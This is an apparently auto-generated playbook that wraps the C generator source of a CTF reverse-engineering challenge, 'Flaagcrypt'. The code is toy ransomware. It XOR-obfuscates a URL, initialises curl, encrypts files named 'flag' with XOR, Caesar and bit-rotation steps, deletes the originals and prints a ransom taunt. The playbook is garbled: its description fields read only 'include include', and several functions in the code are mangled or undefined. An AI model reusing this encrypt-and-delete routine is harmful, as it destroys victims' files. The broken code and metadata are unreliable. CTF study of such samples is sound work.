# gen

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C48CF48C94C01EBE`
> Repository: CaliphalHounds/nnctf2025_writeups
> Original path: rev/Flaagcrypt/gen/main.c
> Source: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/rev/Flaagcrypt/gen/main.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `binary_patching`
**Platform:** Unknown
**Difficulty:** 

## Description

include  include  include  include  include

## Concept

include  include  include  include  include

## Objective

Use the documented gen script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- gen
- reverse_engineering

## Tools

curl, file

## Phases

### analysis: Review the documented script

include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: gen

Run the documented gen script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 

char urls[20][20] = { "asdow90qwmfuisd" };
char url1[50] = "qwimldfmw9823fiufsd";
char url3[50] = "89jdqlwm329iedakpdaas";
char url4[50] = "aspdkqw9k23euiwq8diodasd";
char url5[50] = "aijds3q89qoasdf4d09fkeokf";
char url6[50] = "owijdasjopjgre0kfe";
char url7[50] = "asomdasej8ffmkñdklmqmasdmaldmf";
char url8[50] = "ñiñiñiñiñiñiñiiñiñiñiñiñiñiiñ";
char url9[50] = "oidoamdqwujdnsfnserpfposkdf";

const char *quijote_fragment[] __attribute__((used)) = {
    "En un lugar de la Mancha, de cuyo nombre no quiero acordarme, no ha mucho tiempo que vivía un hidalgo de los de lanza en astillero, adarga antigua, rocín flaco y galgo corredor.",
    "Una olla de algo más vaca que carnero, salpicón las más noches, duelos y quebrantos los sábados, lantejas los viernes, algún palomino de añadidura los domingos, consumían las tres partes de su hacienda.",
    "El resto della concluían sayo de velarte, calzas de velludo para las fiestas, con sus pantuflos de lo mesmo, y los días de entresemana se honraba con su vellorí de lo más fino.",
    "Tenía en su casa una ama que pasaba de los cuarenta y una sobrina que no llegaba a los veinte, y un mozo de campo y plaza que así ensillaba el rocín como tomaba la podadera.",
    "Frisaba la edad de nuestro hidalgo con los cincuenta años.",
    "Era de complexión recia, seco de carnes, enjuto de rostro, gran madrugador y amigo de la caza.",
    "Quieren decir que tenía el sobrenombre de «Quijada», o «Quesada», que en esto hay alguna diferencia en los autores que deste caso escriben, aunque por conjeturas verisímiles se deja entender que se llamaba «Quijana».",
    "Pero esto importa poco a nuestro cuento: basta que en la narración dél no se salga un punto de la verdad.",
    "Es, pues, de saber que este sobredicho hidalgo, los ratos que estaba ocioso —que eran los más del año—, se daba a leer libros de caballerías, con tanta afición y gusto, que olvidó casi de todo punto el ejercicio de la caza y aun la administración de su hacienda;",
    "y llegó a tanto su curiosidad y desatino en esto, que vendió muchas hanegas de tierra de sembradura para comprar libros de caballerías en que leer, y, así, llevó a su casa todos cuantos pudo haber dellos;",
    "y, de todos, ningunos le parecían tan bien como los que compuso el famoso Feliciano de Silva, porque la claridad de su prosa y aquellas entricadas razones suyas le parecían de perlas, y más cuando llegaba a leer aquellos requiebros y cartas de desafíos, donde en muchas partes hallaba escrito:",
    "«La razón de la sinrazón que a mi razón se hace, de tal manera mi razón enflaquece, que con razón me quejo de la vuestra fermosura».",
    "Y también cuando leía: «Los altos cielos que de vuestra divinidad divinamente con las estrellas os fortifican y os hacen merecedora del merecimiento que merece la vuestra grandeza...»"
};

char encText[] = "▒█████   ▒█████   ██▓███    ██████\n\
▒██▒  ██▒▒██▒  ██▒▓██░  ██▒▒██    ▒ \n\
▒██░  ██▒▒██░  ██▒▓██░ ██▓▒░ ▓██▄   \n\
▒██   ██░▒██   ██░▒██▄█▓▒ ▒  ▒   ██▒\n\
░ ████▓▒░░ ████▓▒░▒██▒ ░  ░▒██████▒▒\n\
░ ▒░▒░▒░ ░ ▒░▒░▒░ ▒▓▒░ ░  ░▒ ▒▓▒ ▒ ░\n\
  ░ ▒ ▒░   ░ ▒ ▒░ ░▒ ░     ░ ░▒  ░ ░\n\
░ ░ ░ ▒  ░ ░ ░ ▒  ░░       ░  ░  ░  \n\
    ░ ░      ░ ░                 ░  ";

char encText2[] = "███████╗███████╗███████╗    ██╗   ██╗ █████╗ ██╗██╗\n\
██╔════╝██╔════╝██╔════╝    ╚██╗ ██╔╝██╔══██╗██║██║\n\
███████╗█████╗  █████╗       ╚████╔╝ ███████║██║██║\n\
╚════██║██╔══╝  ██╔══╝        ╚██╔╝  ██╔══██║╚═╝╚═╝\n\
███████║███████╗███████╗       ██║   ██║  ██║██╗██╗\n\
╚══════╝╚══════╝╚══════╝       ╚═╝   ╚═╝  ╚═╝╚═╝╚═╝";

char key[50];
int keyLen=44;

char url[] = { 0x1, 0x10, 0x3, 0x15, 0x3, 0x17, 0x1d, 0x50, 0x6, 0x12, 0xd, 0x8, 0x0, 0x40, 0x9, 0x0, 0x7, 0x1a, 0x1e, 0x19, 0x5, 0x8, 0x50, 0xb, 0x47, 0x57, 0xe, 0x17, 0x48, 0xa, 0x5, 0x5e, 0xe, 0xa, 0xb, 0x5e, 0x52, 0x40, 0x4b, };
int urlLen = 39;

char url2[] = "idwe9823nsadsnjaksnqdd8d29jdfij3489fasdpkwdkoqk2390kasd";

char test_url[] = "test";

char buffer[100];

void print_hex(const char *s) {
    while (*s) {
        printf("0x%02x, ", (unsigned int) *s++);
    }
    printf("\n");
}

void xorEncode() {
    for (int i = 0; i > (8 - shift));
}

void encrypt_file(const char filename[]) {
    FILE* src_file;
    FILE* enc_file;
    char ch;

    // Open source file for reading
    src_file = fopen(filename, "rb");
    if (!src_file) {
        fprintf(stderr, "Error opening source file: %s\n", filename);
        return;
    }

    char dst_filename[strlen(filename) + 10];

    sprintf(dst_filename, "%s.crypt", filename);

    // Create a copy of the file for encryption
    enc_file = fopen(dst_filename, "wb");
    if (!enc_file) {
        fclose(src_file);
        fprintf(stderr, "Error creating encrypted file.\n");
        return;
    }

    int keyIdx = 0;

    // Read and encrypt each character from the source file
    while ((ch = fgetc(src_file)) != EOF) {
        #ifdef DEBUG
        printf("%c\n", ch);
        #endif
        
        // Perform XOR with key
        ch ^= (unsigned char)key[keyIdx % keyLen];

        // Apply Caesar cipher
        ch += key[keyIdx % keyLen] % 16;

        // Apply bit rotation
        ch = rotate_bit(ch, key[keyIdx % keyLen] % 8);

        // Write encrypted character to the new file
        fputc(ch, enc_file);

        keyIdx++;
    }

    // Close both files
    fclose(src_file);
    fclose(enc_file);

    printf("File encrypted successfully.\n");
}

int main() {
    srand(time(0));
    curl_global_init(CURL_GLOBAL_DEFAULT);

    xorEncode();

    if (!check_stop_condition()) {
        return 0;
    } 

    DIR *dir;
    struct dirent *entry;

    dir = opendir(".");  // Open current directory.
    if (dir == NULL) {
        return 0;
    }

    for (int i = 1; i d_name, "flag") != NULL) {
            encrypt_file(entry->d_name);
            remove(entry->d_name);
        }
    }

    printf("NavajaCrypt v.XXX\nLaunching payload...\n",encText);

    printf("%s\n",encText);
    printf("Your files were encrypted... LOL...\nGood luck getting the key out!\n...\n...\n");
    printf("%s\n", encText2);

    closedir(dir);  // Close the directory.

    return 0;

}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `CaliphalHounds/nnctf2025_writeups`
- Path: `rev/Flaagcrypt/gen/main.c`
- Commit: `6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692`
- URL: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/rev/Flaagcrypt/gen/main.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
